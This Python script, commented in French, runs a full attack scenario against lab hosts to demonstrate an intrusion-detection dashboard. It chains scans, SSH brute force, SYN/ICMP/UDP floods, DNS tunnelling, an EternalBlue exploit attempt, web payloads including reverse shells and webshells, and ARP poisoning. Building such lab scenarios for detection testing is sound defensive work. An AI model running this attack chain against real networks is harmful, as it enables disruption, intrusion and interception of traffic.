"""
attacks/run_all.py — scénario d'attaque complet pour la démo du dashboard.
Usage : sudo python -m attacks.run_all [victime] [passerelle]
        sudo python -m attacks.run_all 192.168.56.20 192.168.56.1
        sudo python -m attacks.run_all --quick            # les 4 étapes historiques

Enchaîne TOUTES les familles d'attaques détectables par SENTINEL-IDS :
reconnaissance réseau/web, force brute, DoS (SYN/ICMP/UDP), scans furtifs,
tunneling DNS, SMB/EternalBlue, attaques applicatives (SQLi/XSS/LFI/RFI/
injection de commandes/webshell/CVE connues/reverse shell/C2/cryptominage),
et MITM ARP. Observe le dashboard (mode Temps réel) pendant l'exécution.

Les détections HIDS "locales" (altération de fichier, processus offensif)
s'exécutent SUR une cible, pas depuis l'attaquant réseau — voir le résumé
affiché en fin de script.
"""
import sys
import time

from attacks import (arp_poison, brute_force, dns_tunnel, icmp_flood,
                      port_scan, smb_probe, stealth_scan, syn_flood,
                      udp_flood, udp_scan, web_payloads)

STEP = 0
TOTAL = 11


def _step(label):
    global STEP
    STEP += 1
    print(f"\n[{STEP}/{TOTAL}] {label}")


def quick(victim, gateway):
    """Les 4 étapes historiques (scénario court)."""
    print("=== Scénario d'attaque LAN (démo rapide) ===")
    print("\n[1/4] Reconnaissance : balayage de ports")
    port_scan.scan(victim, range(1, 150))
    time.sleep(3)
    print("\n[2/4] Force brute SSH")
    brute_force.brute(victim, 22, 25)
    time.sleep(3)
    print("\n[3/4] Déni de service (SYN flood)")
    syn_flood.flood(victim, 80, 400)
    time.sleep(3)
    print("\n[4/4] Man-in-the-Middle (ARP poisoning)")
    arp_poison.poison(victim, gateway, 15)
    print("\n=== Scénario terminé — observe le dashboard ===")


def full(victim, gateway, demo_host="192.168.56.10", demo_port=8081):
    """Le scénario complet : toutes les familles d'attaques détectables."""
    print("=== Scénario d'attaque LAN complet (démo SENTINEL-IDS) ===")

    _step("Reconnaissance : balayage de ports TCP (PortScan)")
    port_scan.scan(victim, range(1, 150))
    time.sleep(2)

    _step("Reconnaissance : scans furtifs TCP (FIN / NULL / XMAS)")
    for kind in ("fin", "null", "xmas"):
        stealth_scan.scan(victim, kind, range(1, 15))
    time.sleep(2)

    _step("Reconnaissance : balayage de ports UDP")
    udp_scan.scan(victim)
    time.sleep(2)

    _step("Force brute (comptage réseau, tous protocoles surveillés)")
    brute_force.brute(victim, 22, 25)
    time.sleep(2)

    _step("Déni de service : inondation SYN")
    syn_flood.flood(victim, 80, 400)
    time.sleep(2)

    _step("Déni de service : inondation ICMP")
    icmp_flood.flood(victim, 200)
    time.sleep(2)

    _step("Déni de service : inondation UDP")
    udp_flood.flood(victim, 53, 250)
    time.sleep(2)

    _step("Tunneling DNS (exfiltration simulée)")
    dns_tunnel.tunnel(victim)
    time.sleep(2)

    _step("SMBv1 / EternalBlue (MS17-010)")
    smb_probe.probe(victim, exploit=False)
    smb_probe.probe(victim, exploit=True)
    time.sleep(2)

    _step("Attaques applicatives : SQLi, XSS, LFI/RFI, injection de commandes, "
          "webshell, CVE connues, reverse shell, C2/malware, cryptominage "
          "(-> cible de démonstration en clair sur le conteneur ids)")
    web_payloads.run_all(demo_host, demo_port)
    time.sleep(2)

    _step("Man-in-the-Middle : empoisonnement ARP")
    arp_poison.poison(victim, gateway, 15)

    print("\n=== Scénario complet terminé — observe le dashboard (mode Temps réel) ===")
    print("Pour compléter avec les détections HIDS locales (post-compromission),")
    print("exécute sur une cible :")
    print("  docker exec target-ubuntu python -m attacks.file_tamper")
    print("  docker exec target-ubuntu python -m attacks.suspicious_process")
    print("  docker exec target-ubuntu python -m attacks.suspicious_process --cpu")
    print("  docker exec target-ubuntu python -m attacks.brute_force 192.168.56.20 --real")


if __name__ == "__main__":
    args = [a for a in sys.argv[1:] if not a.startswith("--")]
    victim = args[0] if len(args) > 0 else "192.168.56.20"
    gateway = args[1] if len(args) > 1 else "192.168.56.1"
    if "--quick" in sys.argv:
        quick(victim, gateway)
    else:
        full(victim, gateway)
